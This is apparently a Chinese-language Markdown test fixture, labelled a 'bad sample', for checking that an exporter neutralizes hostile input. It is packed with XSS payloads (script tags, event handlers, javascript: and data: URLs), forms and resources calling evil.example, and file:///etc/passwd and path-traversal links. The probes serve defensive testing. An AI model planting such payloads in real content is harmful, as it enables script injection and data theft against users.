---
format: cheatsheet
note: 这份文件是测试用的「坏」样本：每一段都想让导出的文件运行点什么、或者去外面取点什么。
---

# 坏样本 <img src=x onerror=alert(1)> <script>alert('h1')</script>

开头的话 <script>window.pwned = 1</script> 之后。<iframe src="https://evil.example/frame"></iframe>
<base href="https://evil.example/"> <link rel="stylesheet" href="https://evil.example/a.css"> <meta http-equiv="refresh" content="0;url=https://evil.example/">

<style>@import url(https://evil.example/b.css); body { background: url(https://evil.example/bg.png) }</style>

<div onclick="alert(2)" style="position:fixed;top:0;left:0;width:100%;height:100%;background:url(https://evil.example/c.png)">盖住整页的一层</div>

<form action="https://evil.example/post"><input name="a" value="b"><button formaction="https://evil.example/p2">交</button></form>

<object data="https://evil.example/o.swf"></object> <embed src="https://evil.example/e.swf"> <video src="https://evil.example/v.mp4" autoplay></video> <audio src="https://evil.example/a.mp3"></audio>

<svg onload="alert(3)" xmlns="http://www.w3.org/2000/svg"><script>alert(4)</script><foreignObject><iframe src="https://evil.example/f2"></iframe></foreignObject><image href="https://evil.example/i.png"/><a href="javascript:alert(5)"><text>点我</text></a><use href="https://evil.example/s.svg#a"/><animate attributeName="href" to="javascript:alert(6)"/></svg>

<math><mtext><script>alert(7)</script></mtext></math> <details ontoggle="alert(8)" open><summary onclick="alert(9)">自己写的折叠</summary>里面的字</details>

<span style="color:red;background:url(https://evil.example/d.png)">带颜色的字</span> <font color="blue" onmouseover="alert(10)">蓝字</font> <p style="behavior:url(https://evil.example/x.htc)">一段</p>

<!-- 注释里的 <script>alert(11)</script> --> <a href="javascript:alert(12)" target="_blank">原样写的链接</a> <A HREF="JaVaScRiPt:alert(13)">大写的</A>

## L · 链接和图片

### L-01 链接
标签：必抄

[脚本](javascript:alert(20)) [大小写](JaVaScRiPt:alert(21)) [数据](data:text/html;base64,PHNjcmlwdD5hbGVydCgyMik8L3NjcmlwdD4=) [vb](vbscript:msgbox(23))
[本机文件](file:///etc/passwd) [正常的网址](https://example.org/a?b=1&c=2) [邮箱](mailto:a@example.org) [文内](#L-02) [指不到的](#没有这一段) [引用式][坏]
<javascript:alert(24)> <https://example.org/auto>
[带引号](https://example.org/"onmouseover="alert(25)) [带尖括号](<https://example.org/x y" onclick="alert(26)>)

[坏]: javascript:alert(27)

| 名称 | 公式 | 标签 |
|---|---|---|
| 留下的一行 <img src=x onerror=alert(30)> | $x^2$ | 必抄 |
| 不留的一行 <script>alert(31)</script> </tr><tr onclick="alert(32)"> | $\href{javascript:alert(33)}{y}$ | 可删 |

### L-02 图片
标签：待定

![网上的](https://evil.example/track.png) ![脚本](javascript:alert(40)) ![数据里的网页](data:text/html;base64,PHNjcmlwdD5hbGVydCg0MSk8L3NjcmlwdD4=)
![数据里的 SVG](data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9ImFsZXJ0KDQyKSIvPg==) ![系统文件](/etc/passwd) ![往上走](../../../../../../etc/hosts)
![真的图](ok.png "标题里 \" onerror=\"alert(43)") ![假的图](fake.png) ![带脚本的 SVG](bad.svg) ![没有的图](none.png) ![设备](/dev/zero)
<img src="ok.png" onerror="alert(44)" onload="alert(45)" srcset="https://evil.example/s.png 2x"> <img src="https://evil.example/raw.png"> <img src='javascript:alert(46)'>

#### L-02e1 一道例题 <script>alert(50)</script>

题目里的字。

##### 解答 <img src=x onerror=alert(51)>

解答里的字 <script>alert(52)</script>。

## M · 公式和图

### M-01 公式
标签：必抄

$\href{javascript:alert(60)}{点}$ $\url{https://evil.example/u}$ $\includegraphics{https://evil.example/g.png}$ $\htmlData{onclick=alert(61)}{x}$
$\htmlStyle{background:url(https://evil.example/k.png)}{x}$ $\htmlId{sec-1}{x}$ $\htmlClass{off}{x}$ $\class{off}{x}$ $\cssId{sec-2}{x}$ $\style{position:fixed}{x}$
$\text{<script>alert(62)</script>}$ $\textcolor{red;background:url(https://evil.example/t.png)}{x}$ $\colorbox{expression(alert(63))}{x}$ $\def\x{\x\x}\x$
$$\sqrt{\frac{a}{b}}\quad\overrightarrow{AB}\quad\cancel{x}\quad\underbrace{a+b}_{n}$$

### M-02 图
标签：可删

```tikz
\node {<script>alert(70)</script>};
```

```tikz preamble
\usepackage{nonexistent-package-for-test}
```

```html
<script>alert(71)</script> 代码块里的要原样显示成字
```

### M-03 没配对的标签
标签：待定

多出来的收尾 </div></section></article></details></div> 之后的字。

<details><summary>没有关的折叠</summary>折叠里面的字

<div><b>没有关的一层

## N · 后面的

### N-01 后面的一条
标签：必抄

这一条不该掉进前面没有关的那一层里。
